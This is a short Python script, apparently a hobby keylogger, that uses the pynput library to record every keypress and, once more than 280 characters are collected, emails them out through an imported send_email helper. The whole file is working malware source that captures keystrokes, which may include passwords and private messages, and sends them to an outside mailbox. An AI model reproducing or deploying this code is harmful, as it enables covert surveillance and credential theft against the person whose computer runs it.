from pynput.keyboard import Key, Listener 
from smtp_mail import send_email


keys = ''

def on_press(key):
    print(key)
    global keys, count 
    keys += str(key)
    print(len(keys), keys)
    if len(keys) > 280:
        send_email(keys)
        keys=''

try: 
    print('Listening the keys...')
    with Listener(on_press=on_press) as Listener:
        Listener.join()

except: 
    print("Key listener Stopped...")


if __name__ == '__main__':
    print("That's the wing function")

